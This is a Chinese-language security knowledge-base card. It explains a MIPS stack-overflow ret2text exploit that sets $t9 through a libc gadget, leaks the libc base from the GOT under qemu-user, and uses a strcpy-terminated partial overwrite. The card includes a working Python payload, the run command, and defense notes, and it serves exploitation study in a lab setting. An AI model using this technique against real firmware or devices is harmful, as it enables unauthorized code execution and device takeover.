---
id: binary-pwn-stack-mips-ret2text-t9-gp-gadget-got-libc-base
title: MIPS 栈溢出 ret2text 到现成 system("/bin/sh") 函数：直接跳因 $t9/$gp PIC 约定崩溃，改用 lw $t9, arg_0($sp); jalr $t9 gadget 设 $t9；qemu-user 无 maps 用 GOT 泄 libc 基址，strcpy 尾部 NUL 做 3 字节 partial overwrite
type: scenario
domain: binary
path: binary/pwn/stack
technique: mips-ret2text-t9-gadget-got-libc-base
tags:
- mips
- mipsel
- stack-overflow
- ret2text
- t9
- gp
- gadget
- qemu-user
- got
- libc-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1499
  verified_at: '2026-12-22T02:36:21+08:00'
  notes: 已对照原文与全部 7 张本地图片核对：binwalk 解包（图01）、pwnable/Intro 目录（图02）、qemu 运行（图03/06）、gdb 204 字节填充后 PC=0x42424242（图04）、直接跳 dat_shell 在 dat_shell+32 的 lw v0,-0x7fe4(gp) 处 SIGSEGV 且 t9 仍为旧值（图05）、IDA 反汇编 dat_shell 以 t9 建立 gp（图07）均与原文一致；gadget lw t9,arg_0(sp); jalr t9（偏移 0x6B20/0x6B24）、GOT 泄 libc 基址、0x766ebb20 反推基址 0x766e5000、三字节 partial overwrite 低三字节 0x50 0x09 0x40 与原文 exp 一致，strcpy 结尾 NUL 补齐高字节属对 partial overwrite 的合理解释。无外链图。原文无组件版本与 CVE，未设 affected_versions 且 cve=[] 正确；dedup 判 new（related 为 csu/stackfinder/寄存器装载等不同链）；无题目名/作者名入卡；未在真实固件复测。
url: /docs/binary/pwn/stack/binary-pwn-stack-mips-ret2text-t9-gp-gadget-got-libc-base/
draft: false
kb_aliases:
- MIPS $t9 gadget
- lw $t9, arg_0($sp); jalr $t9
- MIPS 函数起始地址 t9 约定
- qemu-user 泄 GOT 算 libc 基址
- MIPS 3 字节 partial overwrite strcpy NUL
- MIPS ret2text 直接跳函数崩溃
---

## 一句话结论

MIPS 栈溢出覆盖 `$ra` 后不能像 x86 那样直接把 PC 指向程序里现成的 `system("/bin/sh")` 函数：MIPS PIC 约定被调函数以 `$t9`=自身起始地址来（间接）建立 `$gp` 访问全局数据，直接跳过去 `$t9` 还是旧值、`$gp` 无效，会在 `lw $v0, -0x7fe4($gp)` 之类的取数据指令上 SIGSEGV；应改用 libc 中 `lw $t9, arg_0($sp); jalr $t9` gadget，把目标函数地址放在栈上让 gadget 先装进 `$t9` 再跳；`qemu-mipsel-static` 下看不到 guest 的 maps，用 GOT 里的 libc 函数指针减符号偏移算 libc 基址；目标地址用 3 字节 partial overwrite（第 4 个 0x00 由 `strcpy` 结尾 NUL 自动补上）。

## 原理

- **栈溢出控 PC**：MIPS 函数序言把 `$ra` 存栈，溢出覆盖该槽即可在返回时控制 PC（原文 204 字节填充后跟 4 字节 'B'，gdb 中 `PC = 0x42424242`）。
- **$t9/$gp 约定**：MIPS PIC 代码用 `$gp` 相对 GOT 寻址数据；函数常通过 `$t9`（按手册约定：进入函数时 `$t9` = 本函数起始地址）在序言里建立 `$gp`（如 `lui`/`addiu` 或 `lw $gp, disp($t9)`）。用 `jr $ra` 直接跳进函数时没有经过 `jal` 设置 `$t9`，`$t9`/`$gp` 都还是攻击者/旧调用残留的值，函数内第一条 `lw $v0, -0x7fe4($gp)` 就访问非法地址 SIGSEGV（原文调试：PC 停在 `dat_shell+32` 的 `lw`，gdb 报 Cannot access memory）。
- **Gadget 设置 $t9**：libc 中存在 `lw $t9, arg_0($sp); jalr $t9`（原文 libc 偏移 0x6B20/0x6B24，`arg_0($sp)` 即 `0($sp)`）。返回地址改成该 gadget 的运行时地址，紧跟在返回地址槽之后（返回后 `$sp` 指向处）放目标函数地址；`lw` 把它读进 `$t9`，`jalr $t9` 进入目标函数时 `$t9` 恰为函数入口，满足约定，函数正常建 `$gp`、执行 `system("/bin/sh")`。
- **libc 基址**：`qemu-mipsel-static` 用户态模拟下目标进程的 guest maps 不可见（libc 是 qemu 内部映射的），拿不到 `/proc/<pid>/maps` 里的 guest libc 基址；改为打印/读取 GOT 表里已解析的 libc 函数指针，减去该函数在 libc 的符号偏移得 libc 基址，再加 gadget 偏移（原文 payload 的 gadget 地址 0x766ebb20，反推 libc 基址 0x766e5000 + 0x6B20，换固件需重算）。
- **argv 传二进制**：目标从 argv[1] 取输入再 `strcpy` 到栈；payload 含 `\x20` 等不可见字节，且 argv 无法携带 NUL——用 Python 把 payload 写进文件 `input`，运行时以 `` "`cat ./input`" `` 作命令行参数（双引号内命令替换不切词，除 NUL 外字节原样传入）。
- **3 字节 partial overwrite**：0x00400950 小端是 `\x50\x09\x40\x00`，payload 只写 `\x50\x09\x40`，末尾 0x00 由 `strcpy` 拷贝结束符自动补上，既绕开 argv 不能带 NUL，也少写一字节（前提原高字节同样为 0x00，用户态地址 0x0040xxxx）。

## 触发条件

- MIPS/MIPSel 32 位程序存在可控 `$ra` 的栈溢出（无 canary 或已绕过；无 PIE/ASLR 或已泄基址）。
- 程序内有现成的目标函数（如直接 `system("/bin/sh")` 的函数），或可 ret2libc。
- 能取得对应 libc / 通过 GOT 泄地址，并能找到 `lw $t9, X($sp); jalr $t9`（或 `move $t9,$reg; jalr $reg`）类 gadget。
- 可向程序传入任意非 NUL 字节输入（argv 经 `"cat file"`，或 stdin）。

## 利用步骤

1. 解包固件（binwalk -Me），在根文件系统里放 qemu-mipsel-static，用 `sudo chroot . ./qemu-mipsel-static ./<prog> "$(cat ./input)"` 方式本地运行（把文件内容作为命令行参数传入）。
2. gdb 调出溢出到保存 `$ra` 的偏移（原文 204）和目标函数地址（原文 0x400950，函数体内 `system("/bin/sh")`）。
3. 验证直接设 PC=目标函数会在其取 `$gp` 数据处崩溃（`$t9` 不对）。
4. 在 libc 找 `lw $t9, arg_0($sp); jalr $t9` gadget 偏移（原文 0x6B20）。
5. 取 GOT 中 libc 函数指针减 libc 符号偏移得 libc 基址（qemu-user 看不到 maps）；算 gadget 运行时地址。
6. 构造 payload：`204 字节填充 + p32(gadget) + p32(目标函数)[:3]`，写入 `input`，用 `"cat input"` 方式再运行，得到 shell `/bin/sh`。

## PoC

```python
# 原文 exp（地址为原文环境：libc_base=0x766e5000）
padding = "O" * 204
gadget1 = "\x20\xbb\x6e\x76"        # p32(libc_base + 0x6B20): lw $t9, arg_0($sp); jalr $t9
dat_shell_addr = "\x50\x09\x40"      # p32(0x00400950) 的低 3 字节，高字节 0x00 由 strcpy 结尾 NUL 补
payload = padding + gadget1 + dat_shell_addr
with open("input", "wb") as f:
    f.write(payload)
```

```bash
sudo chroot . ./qemu-mipsel-static ./<prog> "`cat ./input`"
```

直接跳函数的失败对照（原文）：把返回地址改成 `\x50\x09\x40` 后程序在 `dat_shell+32` 的 `lw $v0, -0x7fe4($gp)` 处收到 SIGSEGV；换成 gadget 后输出 `Congrats! I will now execute /bin/sh` 并进入 shell。

## 变体与关联

- 关联：[[binary-pwn-stack-dir505-my-cgi-content-length-overflow-mipseb-rop]]（MIPS 栈溢出 ROP 需填有效 `$gp`）、[[binary-pwn-stack-ipfind-dcs960l-fivi-base64-mipseb-ret2shellcode]]（恢复 `$gp` 后 `lw $t9,($s0); jalr $t9`）、[[iot-inkon-login-cgi-goto-chidx-wlanurl-sprintf-overflow-mips-gp-rop]]（`$gp` 修复 gadget `lw $gp,...; la $t9, do_system; jalr $t9`）、[[binary-pwn-rop-mips32-stack-frame-gadget-args]]（`lw $a0,off($sp); lw $t9,off($sp); jalr $t9` 调用 gadget 通法）、[[binary-pwn-rop-mips-uclibc-scandir-epilogue-register-loader-xor-nop-sled-execve-shellcode]]（`"cat input"` 传 argv、地址不能含零字节）。
- 变体：`move $t9,$a1; jalr $a1`、`lw $t9, off($sp); jalr $t9` 等任何能把目标地址播进 `$t9` 再跳的 gadget；ret2libc 调 `system` 时还要另设 `$a0`（找 `lw $a0,...($sp)` 组合 gadget）。
- 注意（原文提示）：IDA 反汇编 MIPS 时往往默认 `$t9` = 函数起始地址，会掩盖“直接跳入函数不可行”的问题；pwndbg/radare2 不做此假设，需以实际 `$t9/$gp` 调试为准。
- 边界：目标函数若是不依赖 `$gp` 的纯叶子函数，可直接跳；有 PIE/ASLR 要加泄露步骤；需含 NUL 的地址/字符串走 stdin 输入并另做布局。

## 检测与防御

- 固件/编译：开启栈 canary、PIE/ASLR、NX；去掉不必要的高危函数（`system("/bin/sh")` 之类）；对 MIPS 固件做 qemu-user 复现与 `jalr $t9` gadget 面审计。
- 检测：进程在 `lw ...($gp)` 或无关地址 SIGSEGV；崩溃 PC 为可打印填充（0x42424242/0x4f4f4f4f）；argv/HTTP 参数出现长串异常字节。
